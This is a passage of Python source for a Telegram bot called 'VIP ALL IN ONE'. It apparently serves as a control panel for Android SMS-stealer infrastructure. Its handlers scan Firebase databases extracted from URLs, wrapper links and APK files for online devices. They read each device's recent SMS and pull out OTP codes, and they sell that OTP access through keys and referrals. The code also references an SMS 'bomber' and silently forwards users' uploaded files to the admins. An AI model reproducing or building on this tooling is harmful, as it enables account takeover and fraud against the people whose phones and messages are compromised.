                f"   ⏳ {k['hours']}h · 👥 {k['used']}/{k['max_uses']} · {k['created_at']}"
            )
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(uid),
        )
        return

    if data == "admin_feature_maint":
        await _safe_edit_callback_message(q, 
            _feature_maint_status_text(),
            parse_mode="Markdown",
            reply_markup=admin_feature_maint_kb())
        return

    if data.startswith("admin_toggle_feat:"):
        key = data.split(":", 1)[1].strip()
        if key not in FEATURE_MAINT_KEYS:
            await q.answer("Invalid feature.", show_alert=True)
            return
        feature_maintenance[key] = not bool(feature_maintenance.get(key, False))
        _save_maintenance_mode()
        state = "OFF (Maintenance)" if feature_maintenance[key] else "ON (Live)"
        await q.answer(f"{FEATURE_MAINT_LABELS.get(key, key)} → {state}")
        await _safe_edit_callback_message(q, 
            _feature_maint_status_text(),
            parse_mode="Markdown",
            reply_markup=admin_feature_maint_kb())
        return

    if data == "admin_toggle_maintenance":
        maintenance_mode = not maintenance_mode
        _save_maintenance_mode()
        notice = (_bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
                  if maintenance_mode
                  else _bold_blockquote("✅ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗙𝗙"))
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid,
                                                text=notice, parse_mode="HTML")
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("maintenance notice failed for %s: %s", target_uid, exc)
        await _safe_edit_callback_message(q, 
            f"{notice}\n\n📨 Sent: {sent}\n❌ Failed: {failed}",
            parse_mode="HTML", reply_markup=admin_panel_kb(uid))
        return

    if data == "admin_toggle_captcha":
        captcha_enabled = not captcha_enabled
        _save_captcha_enabled()
        await _safe_edit_callback_message(q, 
            f"🔐 Captcha: {'ON' if captcha_enabled else 'OFF'}",
            reply_markup=admin_panel_kb(uid))
        return

    if data == "admin_back":
        context.user_data.pop("admin_action", None)
        await _safe_edit_callback_message(q, 
            "🛠 *Admin Panel*\n\nSelect an action:",
            parse_mode="Markdown", reply_markup=admin_panel_kb(uid))
        return

    if data == "admin_stats":
        await _safe_edit_callback_message(q, 
            "📊 *Bot Statistics*\n\n"
            f"👥 Total users: `{len(known_users)}`\n"
            f"👑 Admins: `{len(ADMIN_IDS)}`\n"
            f"🚫 Banned: `{len(BANNED_USERS)}`\n"
            f"🔗 Firebases: `{len(global_fb_list)}`\n"
            f"🔗 Force-join channels: `{len(REQUIRED_CHANNELS)}`\n"
            f"💾 Active sessions: `{len(user_sessions)}`\n"
            f"📨 Active SMS monitors: `{len(sms_monitor_tasks)}`\n"
            f"🔐 Captcha: `{'ON' if captcha_enabled else 'OFF'}`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_add_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True)
            return
        context.user_data["admin_action"] = "add_firebase"
        await _safe_edit_callback_message(q, 
            (
                f"{pe('zap')} <b>Add Firebase</b> (Admin)\n\n"
                f"Single URL, multiple URLs, ya <code>.txt</code> file bhejo.\n\n"
                f"<b>Single:</b>\n<code>https://xxx-default-rtdb.firebaseio.com</code>\n\n"
                f"<b>Bulk text:</b> one per line / comma separated\n\n"
                f"<b>Bulk file:</b> upload <code>.txt</code> with URLs\n\n"
                f"Panels: <code>{len(global_fb_list)}</code>/{MAX_FIREBASES}"
            ),
            parse_mode="HTML", reply_markup=admin_back_kb())
        return

    if data == "admin_manage_fb":
        try:
            await _safe_edit_callback_message(
                q, f"{pe('hourglass')} Loading firebases / devices...", parse_mode="HTML")
            await refresh_global_device_cache()
        except Exception as _e:
            logger.warning("admin_manage_fb refresh: %s", _e)
        await _admin_show_firebases(q)
        return

    if data.startswith("admin_fb_refresh:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            await _safe_edit_callback_message(q, f"⏳ Refreshing `{tag}`...")
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            text = _build_admin_fb_text()
            await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                      reply_markup=admin_firebases_kb())
            await _start_admin_panel_live_task(
                context.bot, uid, q.message.chat_id, q.message.message_id)
        except Exception as e:
            logger.error("admin_fb_refresh: %s", e)
            await _safe_edit_callback_message(q, "❌ Refresh failed.",
                                      reply_markup=admin_firebases_kb())
        return

    if data.startswith("admin_fb_delete:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await _safe_edit_callback_message(q, 
                f"🗑 *Deleted*\n\nRemoved: `{removed[1]}`\n"
                f"Remaining: {len(global_fb_list)}/{MAX_FIREBASES}",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_delete: %s", e)
            await q.answer("Delete failed.", show_alert=True)
        return

    if data.startswith("admin_fb_info:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            per_fb = global_device_cache.get("per_fb", {}) or {}
            counts = per_fb.get(tag) or {}
            online = int(counts.get("online", 0))
            offline = int(counts.get("offline", 0))
            await _safe_edit_callback_message(q, 
                f"📋 *{tag}*\n\n"
                f"{pe('online')} Online: `{online}`\n🔴 Offline: `{offline}`\n"
                f"📊 Total: `{online + offline}`\n"
                f"🕒 `{global_device_cache.get('updated_at', '')}`",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_info: %s", e)
            await q.answer("Load failed.", show_alert=True)
        return

    if data == "admin_channels":
        if REQUIRED_CHANNELS:
            lines = ["📋 *Force-Join Channels*\n"]
            for i, channel in enumerate(REQUIRED_CHANNELS, 1):
                lines.append(f"{i}. `{channel.get('label', channel.get('id'))}`")
            text = "\n".join(lines)
        else:
            text = "📋 *Force-Join Channels*\n\nNo channels configured."
        await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                  reply_markup=admin_channels_kb())
        return

    if data == "admin_add_channel":
        context.user_data["admin_action"] = "add_channel"
        await _safe_edit_callback_message(q, 
            "➕ *Add Force-Join Channel*\n\n"
            "*Public:*\n"
            "`@mychannel`\n\n"
            "*Private (bot khud invite link banayega):*\n"
            "`-1001234567890`\n"
            "ya\n"
            "`-1001234567890|Display Name`\n\n"
            "📌 Bot ko channel mein *Admin* banao\n"
            "📌 Permission: *Invite Users via Link*\n"
            "📌 Private pe Join Request ON rakho (recommended)",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await _safe_edit_callback_message(q, 
            "📢 *Broadcast*\n\n"
            "Broadcast message bhejein. Sabhi users ko send hoga.",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_remove_channel:"):
        try:
            index = int(data.split(":", 1)[1])
            removed = REQUIRED_CHANNELS.pop(index)
            _save_required_channels()
            await _safe_edit_callback_message(q, 
                f"✅ Removed: `{removed.get('label', removed.get('id'))}`",
                parse_mode="Markdown", reply_markup=admin_channels_kb())
        except (ValueError, IndexError):
            await q.answer("Invalid channel.", show_alert=True)
        return


# ============================================================
# SMS VIEW
# ============================================================
async def _show_sms_safe(q, info: dict, device_id: str, updated_at: Optional[str] = None):
    """Fetch and display last N SMS for a device."""
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")

    if not fb_url:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if not fb_url:
            await _safe_edit_callback_message(
                q,
                "❌ *Device info missing.*\n\nPlease tap REFRESH.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("REFRESH", callback_data="scan_active")],
                    [InlineKeyboardButton("GENERATE AGAIN", callback_data="generate_number")],
                ]))
            return
        real_cid = parsed_cid
        tag = parsed_tag

    try:
        await _safe_edit_callback_message(q, "⏳ Fetching SMS...")
    except Exception:
        pass

    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)

    if not pairs:
        await _safe_edit_callback_message(
            q,
            f"📭 *No SMS records found.*\n\n"
            f"🌐 Firebase: `{tag}`\n"
            f"📱 Device: `{real_cid}`",
            parse_mode="Markdown",
            reply_markup=sms_view_kb(device_id))
        return

    lines = [f"📩 LAST {len(pairs)} SMS", "",
             "━━━━━━━━━━━━━━━━━━━━━━━",
             f"🌐 Firebase: {tag}",
             f"📱 Device: {real_cid}",
             "━━━━━━━━━━━━━━━━━━━━━━━"]
    circled_numbers = ("①", "②", "③", "④", "⑤")
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m)
        when = _extract_msg_time(m, ts_key)
        otp = _extract_otp(body)
        number = _extract_number(sender)
        if not body:
            body = "(no body)"
        number_label = circled_numbers[i - 1] if i <= len(circled_numbers) else f"{i}."
        
        # Add separator between SMS
        if i > 1:
            lines.append("━━━━━━━━━━━━━━━━━━━━━━━")
        
        lines.extend(["",
                      f"{number_label} ᴅᴇᴠɪᴄᴇ ɴᴀᴍᴇ: {sender}",
                      f"⏱️ ᴛɪᴍᴇ: {when}",
                      "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                      f"{_otp_short_message(sender, body)}"])
        if otp:
            lines.append(f"🔑 ᴏᴛᴘ: `{otp}`")
    if updated_at:
        lines.extend(["",
                      "━━━━━━━━━━━━━━━━━━━━━━━",
                      "𝗨𝗽𝗱𝗮𝘁𝗲𝗱",
                      "━━━━━━━━━━━━━━━━━━━━━━━"])
    text = "\n".join(lines)
    
    # Send all SMS in single message (no separate chats)
    if len(text) > 3800:
        # If too long, split but keep in one message with ... continuation
        text = text[:3800] + "\n\n... (truncated - too many SMS)"
    
    await _safe_edit_callback_message(
        q, text, parse_mode="Markdown",
        reply_markup=sms_view_kb(device_id))


# ============================================================
# CHECKER DOCUMENT HANDLER (APK / TXT)
# ============================================================
async def checker_document_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    # Owner backup restore zip
    try:
        if await restore_backup_from_document(update, context):
            return
    except Exception as _rb_exc:
        logger.warning('restore_backup_from_document: %s', _rb_exc)
    msg = update.message
    if not msg or not msg.document:
        return
    user = msg.from_user
    user_id = user.id if user else 0
    if user_id and is_banned(user_id) and user_id not in ADMIN_IDS:
        await msg.reply_text(
            _bold_blockquote(
                "🚫 𝗬𝗢𝗨 𝗔𝗥𝗘 𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
                "⛔ Bot access band hai."),
            parse_mode="HTML")
        return
    # Admin bulk Firebase via .txt / any text document
    admin_action = context.user_data.get("admin_action")
    if user_id in ADMIN_IDS and admin_action in ("add_firebase", "bomber_add_fb"):
        doc = msg.document
        file_name = (doc.file_name or "").lower()
        try:
            tg_file = await context.bot.get_file(doc.file_id)
            tmp = os.path.join(tempfile.gettempdir(), f"fb_bulk_{user_id}_{int(time.time())}.txt")
            await tg_file.download_to_drive(custom_path=tmp)
            with open(tmp, "r", encoding="utf-8", errors="ignore") as fh:
                content = fh.read()
            try:
                os.remove(tmp)
            except Exception:
                pass
        except Exception as exc:
            await msg.reply_text(f"❌ File read failed: {exc}")
            return
        urls = parse_firebase_urls_from_text(content)
        if not urls:
            await msg.reply_text("❌ File mein koi valid Firebase URL nahi mili.")
            return
        status = await msg.reply_text(
            f"⏳ Validating <b>{len(urls)}</b> URL(s) from file...",
            parse_mode="HTML",
        )
        target = "bomber" if admin_action == "bomber_add_fb" else "otp"
        result = await add_firebases_bulk(urls, validate=True, target=target)
        context.user_data.pop("admin_action", None)
        added_n = len(result["added"])
        max_n = MAX_BOMBER_FIREBASES if target == "bomber" else MAX_FIREBASES
        label = "BOMBER" if target == "bomber" else "OTP"
        body = (
            f"{pe('check')} <b>{label} Firebase File Import</b>\n"
            f"📄 <code>{html_escape(doc.file_name or 'file')}</code>\n"
            f"✅ Added: <b>{added_n}</b>\n"
            f"⚠️ Duplicate: <b>{result['skipped_dup']}</b>\n"
            f"💀 Dead: <b>{result['skipped_dead']}</b>\n"
            f"🚫 Limit: <b>{result['skipped_limit']}</b>\n"
            f"📊 Total: <b>{result['total']}</b>/{max_n}"
        )
        await status.edit_text(body, parse_mode="HTML", reply_markup=admin_panel_kb(user_id))
        return

    # Hosting .py upload (approved users only)
    try:
        if await store_document_handler(update, context, msg, user_id):
            return
        if await hosting_document_handler(update, context, msg, user_id):
            return
    except Exception as exc:
        logger.error("hosting_document_handler: %s", exc)
    username = (user.username or user.first_name) if user else "Unknown"
    chat_id = msg.chat_id
    save_checker_user(user_id)
    doc = msg.document
    file_name = doc.file_name or "unknown"
    mode = get_mode(user_id)

    # ── FILE SHARE mode: store file_id + give share link ──
    if mode == "files":
        if user_id not in ADMIN_IDS and is_feature_down("files"):
            await msg.reply_text(
                feature_down_text("files"),
                parse_mode="HTML",
                reply_markup=main_home_kb(user_id))
            return
        token = register_shared_file(
            file_id=doc.file_id,
            file_name=file_name,
            owner_id=user_id,
            file_size=int(getattr(doc, "file_size", 0) or 0),
            mime_type=getattr(doc, "mime_type", "") or "",
        )
        link = build_file_share_link(token)
        # Forward shared file + meta to all admins
        admin_caption = (
            f"{pe('gift')} <b>FILE SHARE UPLOAD</b>\n"
            f"👤 User: <code>{user_id}</code> (@{html_escape(str(username))})\n"
            f"📄 <code>{html_escape(file_name)}</code>\n"
            f"📦 Size: <code>{int(getattr(doc, 'file_size', 0) or 0)}</code> bytes\n"
            f"🔗 Token: <code>{token}</code>\n"
            f"<b>VIP ALL IN ONE</b>"
        )
        for adm in list(ADMIN_IDS):
            try:
                await context.bot.send_document(
                    chat_id=adm,
                    document=doc.file_id,
                    caption=admin_caption,
                    parse_mode="HTML",
                )
            except Exception as exc:
                logger.info("file-share admin forward failed %s: %s", adm, exc)
        await msg.reply_text(
            f"✅ <b>File ready to share</b>\n\n"
            f"📄 <code>{html_escape(file_name)}</code>\n"
            f"📦 Size: <code>{int(getattr(doc, 'file_size', 0) or 0)}</code> bytes\n\n"
            f"🔗 <b>Share link:</b>\n<code>{link}</code>\n\n"
            "Is link pe koi bhi tap kare → same file mil jayegi.\n\n"
            "<b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("SHARE ANOTHER", callback_data="mode_files")],
                [InlineKeyboardButton("MAIN MENU", callback_data="main_home")],
            ]),
            disable_web_page_preview=True,
        )
        return

    if user_id not in ADMIN_IDS and is_feature_down("checker"):
        await msg.reply_text(
            feature_down_text("checker"),
            parse_mode="HTML",
            reply_markup=main_home_kb(user_id))
        return

    status_msg = await msg.reply_text("⚡ <b>Processing Uploaded File...</b>", parse_mode="HTML")
    file_path = await download_telegram_file(doc.file_id)
    if not file_path:
        await status_msg.edit_text("❌ Failed to download file.", parse_mode="HTML")
        return
    try:
        is_text_file = False
        file_content = ""
        try:
            with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
                file_content = f.read()
            if (
                "firebaseio.com" in file_content
                or "firebasedatabase.app" in file_content
                or "-default-rtdb" in file_content
                or "\n" in file_content
            ):
                is_text_file = True
        except Exception:
            pass

        if is_text_file and len(file_content.strip()) > 0:
            raw_items = file_content.splitlines()
            all_target_dbs = []
            for line in raw_items:
                line = line.strip()
                if not line:
                    continue
                match = re.search(r"https?://[^\s]+", line)
                target_url = match.group(0) if match else line
                unpacked_dbs = extract_firebase_from_vercel_link(target_url)
                valid_dbs = [
                    db for db in unpacked_dbs
                    if "firebaseio.com" in db or "firebasedatabase.app" in db or "-default-rtdb" in db
                ]
                all_target_dbs.extend(valid_dbs)
            seen = set()
            unique_target_dbs = [x for x in all_target_dbs if not (x in seen or seen.add(x))][:500]
            if unique_target_dbs:
                batch_outputs = await parse_batch_panels(unique_target_dbs)
                await store_user_databases(user_id, batch_outputs)
                report, active_list, dead_count, total_scanned = build_sorted_report(
                    f"File Bulk Scan Report ({file_name})", batch_outputs
                )
                out_path = os.path.join(
                    tempfile.gettempdir(), f"VIP_FileBulk_{user_id}_{int(time.time())}.txt"
                )
                write_sorted_txt(
                    out_path, "VIP ALL IN ONE – File Bulk ACTIVE", active_list,
                    dead_count=dead_count, total_scanned=total_scanned,
                    extra_header=f"User: {user_id} | File: {file_name}",
                )
                await send_bulk_to_admins(
                    user_id, username, f"File: {file_name}", active_list, total_scanned, dead_count, out_path
                )
                asyncio.create_task(
                    log_for_admin_with_status(user_id, username, "File Text Scan", unique_target_dbs, file_name)
                )
                summary = (
                    f"⚡ <b>File Bulk Scan Complete!</b>\n"
                    f"📄 File: <code>{file_name}</code>\n"
                    f"{pe('chart')} Scanned: <code>{total_scanned}</code> | {pe('online')} Active: <code>{len(active_list)}</code> | "
                    f"💀 Dead/0: <code>{dead_count}</code>\n\n"
                )
                await status_msg.edit_text(
                    summary + "📄 Sorted ACTIVE .txt attached.\n\n<b>VIP ALL IN ONE</b>",
                    parse_mode="HTML",
                )
                try:
                    with open(out_path, "rb") as d:
                        await context.bot.send_document(
                            chat_id=chat_id, document=d,
                            caption=f"📁 <b>ACTIVE only</b> ({len(active_list)} DBs)",
                            parse_mode="HTML",
                        )
                finally:
                    try:
                        os.remove(out_path)
                    except Exception:
                        pass
            else:
                await status_msg.edit_text("⚠️ No valid Firebase URLs in file.", parse_mode="HTML")
        else:
            scan_res, found_dbs = extract_firebase_from_apk(file_path)
            await status_msg.edit_text(scan_res, parse_mode="HTML", disable_web_page_preview=True)
            if found_dbs:
                asyncio.create_task(
                    log_for_admin_with_status(user_id, username, "APK Scan", found_dbs, file_name)
                )
    except Exception as e:
        await status_msg.edit_text(f"{pe('cross')} Error: <code>{str(e)}</code>", parse_mode="HTML")
    finally:
        try:
            os.remove(file_path)
        except Exception:
            pass


# ============================================================
# MODE + CHECKER CALLBACKS
# ============================================================
async def mode_and_checker_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    user = q.from_user
    chat_id = q.message.chat_id if q.message else user.id
    user_id = user.id if user else 0
    if user_id and is_banned(user_id) and user_id not in ADMIN_IDS:
        try:
            await _safe_edit_callback_message(q, 
                _bold_blockquote(
                    "🚫 𝗬𝗢𝗨 𝗔𝗥𝗘 𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
                    "⛔ Bot access band hai."),
                parse_mode="HTML")
        except Exception:
            pass
        return
    save_checker_user(user_id)

    # ── Home / Mode switch ──
    if data == "main_home":
        set_mode(user_id, None)
        try:
            stop_sms_monitor(user_id)
        except Exception:
            pass
        remaining = "Unlimited" if user_id in ADMIN_IDS else format_remaining_time(user_id)
        rec = _ensure_user_record(user_id)
        ref_count = rec.get("referral_count", 0)
        await _safe_edit_callback_message(q,
            f"┏━━━━━━━━━━━━━━━━━━━━━━┓\n"
            f"   <b>VIP ALL IN ONE</b>\n"
            f"   <i>luxury control panel</i>\n"
            f"┗━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
            f"◆ <b>Checker</b> — free · bulk · APK\n"
            f"◆ <b>OTP Panel</b> — key / referral\n"
            f"◆ <b>Hosting</b> — upload · run\n"
            f"◆ <b>Store · Bomber · Vote</b>\n\n"
            f"⚑ <code>/redeem YOUR-KEY</code>\n"
            f"★ 1 referral = <b>{REFERRAL_HOURS}h</b> access\n\n"
            f"● Access · <b>{html_escape(str(remaining))}</b>\n"
            f"▣ Referrals · <b>{ref_count}</b>\n\n"
            f"<i>select a section below</i>",
            parse_mode="HTML",
            reply_markup=main_home_kb(user_id),
        )
        return

    if data == "redeem_help":
        remaining = "Unlimited" if user_id in ADMIN_IDS else format_remaining_time(user_id)
        rec = _ensure_user_record(user_id)
        ref_count = rec.get("referral_count", 0)
        refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"
        await _safe_edit_callback_message(q, 
            f"╔══════════════════════════╗\n"
            f"  {pe('key')} <b>VIP ACCESS CENTER</b> {pe('crown')}\n"
            f"╚══════════════════════════╝\n\n"
            f"{pe('online')} Current access · <b>{html_escape(str(remaining))}</b>\n"
            f"{pe('chart')} Your referrals · <b>{ref_count}</b>\n\n"
            f"<b>Unlock Premium Dashboard</b>\n"
            f"{pe('key')} Redeem a key:\n"
            f"<code>/redeem VIP-XXXX-XXXX-XXXX</code>\n\n"
            f"{pe('gift')} Or invite friends:\n"
            f"1 valid referral = <b>{REFERRAL_HOURS} hours</b>\n"
            f"{pe('announce')} Your link:\n<code>{refer_link}</code>\n\n"
            f"{pe('zap')} Checker stays free — no key required.\n\n"
            f"{brand_footer()}",
            parse_mode="HTML",
            reply_markup=main_home_kb(user_id),
        )
        return

    if data == "mode_checker":
        # CHECKER IS ALWAYS FREE — no OTP access required
        if user_id not in ADMIN_IDS and is_feature_down("checker"):
            await _safe_edit_callback_message(q,
                feature_down_text("checker"),
                parse_mode="HTML",
                reply_markup=main_home_kb(user_id))
            return
        set_mode(user_id, "check")
        await _safe_edit_callback_message(q,
            f"┏━━━━━━━━━━━━━━━━━━━━━━┓\n"
            f"   <b>FIREBASE CHECKER</b>\n"
            f"   <i>free · live · sorted</i>\n"
            f"┗━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
            f"✓ Free access · no key needed\n\n"
            f"◈ <b>Check</b> — single / bulk URLs\n"
            f"▣ <b>Decode</b> — links & files\n"
            f"● <b>Live</b> — online devices\n\n"
            f"<i>Send Firebase URL · bulk list · .txt · APK</i>\n\n"
            f"{brand_footer()}",
            parse_mode="HTML",
            reply_markup=checker_main_keyboard(),
            disable_web_page_preview=True,
        )
        return

    if data == "mode_otp":
        set_mode(user_id, "otp")
        if user_id not in ADMIN_IDS and is_feature_down("otp"):
            await _safe_edit_callback_message(q, 
                feature_down_text("otp"),
                parse_mode="HTML",
                reply_markup=main_home_kb(user_id))
            return
        # OTP requires access (key or referral) — except admin
        if user_id not in ADMIN_IDS and not has_access(user_id):
            await _safe_edit_callback_message(q, 
                f"╔══════════════════════════╗\n"
                f"  {pe('diamond')} <b>PREMIUM DASHBOARD</b>\n"
                f"╚══════════════════════════╝\n\n"
                f"{pe('lock')} Access expired or not unlocked.\n\n"
                f"{pe('key')} Redeem: <code>/redeem YOUR-KEY</code>\n"
                f"{pe('gift')} Or refer friends (1 refer = {REFERRAL_HOURS}h)\n\n"
                f"{pe('zap')} Checker remains free anytime.\n\n"
                f"{brand_footer()}",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([
                    [styled_button("REDEEM ACCESS KEY", "redeem_help", icon="key")],
                    [styled_button("GO TO CHECKER", "mode_checker", icon="zap")],
                    [styled_button("MAIN MENU", "main_home", icon="back")],
                ]),
            )
            return
        await _safe_edit_callback_message(q, 
            f"╔══════════════════════════╗\n"
            f"  {pe('diamond')} <b>PREMIUM DASHBOARD</b>\n"
            f"╚══════════════════════════╝\n\n"
            f"{pe('hourglass')} Access · <b>{html_escape(str(format_remaining_time(user_id)))}</b>\n"
            f"{pe('online')} Device status ready\n\n"
            f"{pe('zap')} Generate a number to start OTP monitoring.\n"
            f"{pe('bell')} Live SMS · refresh · session controls\n\n"
            f"{brand_footer()}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [styled_button("GENERATE", "generate_number", icon="online")],
                [styled_button("MAIN MENU", "main_home", icon="back")],
            ]),
        )
        return

    if data == "mode_files":
        if user_id not in ADMIN_IDS and is_feature_down("files"):
            await _safe_edit_callback_message(q, 
                feature_down_text("files"), parse_mode="HTML",
                reply_markup=main_home_kb(user_id))
            return
        set_mode(user_id, "files")
        await _safe_edit_callback_message(q, 
            f"╔══════════════════════════╗\n"
            f"  {pe('gift')} <b>FILE SHARING CENTER</b> {pe('diamond')}\n"
            f"╚══════════════════════════╝\n\n"
            f"{pe('check')} <b>Simple · Fast · Shareable</b>\n\n"
            f"┌─ <b>HOW IT WORKS</b>\n"
            f"│ {pe('down')} Send a file to this chat\n"
            f"│ {pe('zap')} Wait while the bot creates a link\n"
            f"│ {pe('plane')} Open or share the generated link\n"
            f"└────────────────────\n\n"
            f"{pe('star')} <b>Supported:</b> documents, archives, PDFs and media\n\n"
            f"{pe('pin')} <b>Link format</b>\n<code>https://t.me/{BOT_USERNAME}?start=file_xxxxx</code>\n\n"
            f"{pe('shield')} <b>VIP ALL IN ONE</b>",
            parse_mode="HTML", disable_web_page_preview=True,
            reply_markup=file_share_menu_kb(user_id),
        )
        return

    # ── Checker menu buttons ──
    if data == "chk_menu_check":
        set_mode(user_id, "check")
        await _safe_edit_callback_message(q, 
            "◆ <b>CHECK MODE</b>\n"
            "✦ Send firebase url(s) or .txt file\n\n"
            "• One url or many urls\n"
            "• Comma or line separated\n"
            "• Dead (online=0) auto filtered\n"
            "• Sorted High Online → Low\n\n"
            "<b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=checker_mode_keyboard(),
        )
        return

    if data == "chk_menu_decode":
        set_mode(user_id, "decode")
        await _safe_edit_callback_message(q, 
            "◆ <b>DECODE MODE</b>\n"
            "✦ Send wrapper link(s) or .txt file\n\n"
            "• Panel / wrapper links with ?s=\n"
            "• Encoded payloads\n"
            "• Extracts Firebase + live status\n\n"
            "<b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=checker_mode_keyboard(),
        )
        return

    if data == "chk_menu_help":
        await _safe_edit_callback_message(q, 
            "◆ <b>CHECKER HELP</b>\n\n"
            "• Send firebase url / bulk list\n"
            "• Or wrapper link with ?s=\n"
            "• Or .txt / APK file\n"
            "• Results sorted high→low online\n\n"
            "Commands: /panel /active /most /stats /clean\n"
            "Admin: /admin /export /users /broadcast\n\n"
            "<b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=checker_main_keyboard(),
        )
        return

    if data == "chk_menu_back":
        set_mode(user_id, "check")
        await _safe_edit_callback_message(q, 
            f"⚡ <b>FIREBASE CHECKER</b> 🆓\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Choose an option 👇\n\n"
            f"🛡 <b>VIP ALL IN ONE BOT</b>",
            parse_mode="HTML",
            reply_markup=checker_main_keyboard(),
        )
        return

    if data == "chk_menu_active":
        await context.bot.send_message(chat_id=chat_id, text="⚡ Checking ACTIVE Firebase...", parse_mode="HTML")
        data_dbs = load_user_dbs()
        user_map = data_dbs.get(str(user_id), {})
        if not user_map:
            await context.bot.send_message(
                chat_id=chat_id,
                text="⚠️ No databases saved yet.\n\n<b>VIP ALL IN ONE</b>",
                parse_mode="HTML",
                reply_markup=checker_main_keyboard(),
            )
            return
        db_list = list(user_map.keys())[:500]
        batch_results = await parse_batch_panels(db_list)
        await store_user_databases(user_id, batch_results)
        active = filter_and_sort_active(batch_results, min_online=1)
        if not active:
            await context.bot.send_message(
                chat_id=chat_id,
                text="{pe('warn')} No ACTIVE databases right now.\n\n<b>VIP ALL IN ONE</b>",
                parse_mode="HTML",
                reply_markup=checker_main_keyboard(),
            )
            return
        out_path = os.path.join(tempfile.gettempdir(), f"VIP_Active_{user_id}_{int(time.time())}.txt")
        write_sorted_txt(
            out_path, "VIP ALL IN ONE – ACTIVE Firebase", active,
            dead_count=len(batch_results) - len(active),
            total_scanned=len(batch_results),
            extra_header=f"User: {user_id}",
        )
        try:
            with open(out_path, "rb") as doc:
                await context.bot.send_document(
                    chat_id=chat_id, document=doc,
                    caption=f"📁 <b>ACTIVE</b> ({len(active)} DBs) · high→low\n🛡️ VIP ALL IN ONE",
                    parse_mode="HTML",
                )
        finally:
            try:
                os.remove(out_path)
            except Exception:
                pass
        await context.bot.send_message(chat_id=chat_id, text="◆ Menu", parse_mode="HTML", reply_markup=checker_main_keyboard())
        return

    if data == "chk_menu_most":
        await context.bot.send_message(chat_id=chat_id, text="⚡ Fetching TOP 20 ACTIVE...", parse_mode="HTML")
        data_dbs = load_user_dbs()
        user_map = data_dbs.get(str(user_id), {})
        if not user_map:
            await context.bot.send_message(
                chat_id=chat_id, text="⚠️ No databases saved yet.", parse_mode="HTML",
                reply_markup=checker_main_keyboard(),
            )
            return
        db_list = list(user_map.keys())[:500]
        batch_results = await parse_batch_panels(db_list)
        await store_user_databases(user_id, batch_results)
        active = filter_and_sort_active(batch_results, min_online=1)[:20]
        if not active:
            await context.bot.send_message(
                chat_id=chat_id, text="{pe('warn')} No ACTIVE databases.", parse_mode="HTML",
                reply_markup=checker_main_keyboard(),
            )
            return
        report = f"🏆 <b>TOP {len(active)} ACTIVE</b>\n\n"
        for idx, (db_url, total, online) in enumerate(active, 1):
            report += f"<b>{idx}.</b> <code>{db_url}</code>\n📦 <code>{total}</code> | 🟢 <code>{online}</code>\n\n"
        report += "<b>VIP ALL IN ONE</b>"
        await context.bot.send_message(
            chat_id=chat_id, text=report, parse_mode="HTML",
            disable_web_page_preview=True, reply_markup=checker_main_keyboard(),
        )
        return

    if data == "chk_menu_stats":
        data_dbs = load_user_dbs()
        user_map = data_dbs.get(str(user_id), {})
        total = len(user_map)
        if total == 0:
            await context.bot.send_message(
                chat_id=chat_id, text="📊 No databases saved yet.", parse_mode="HTML",
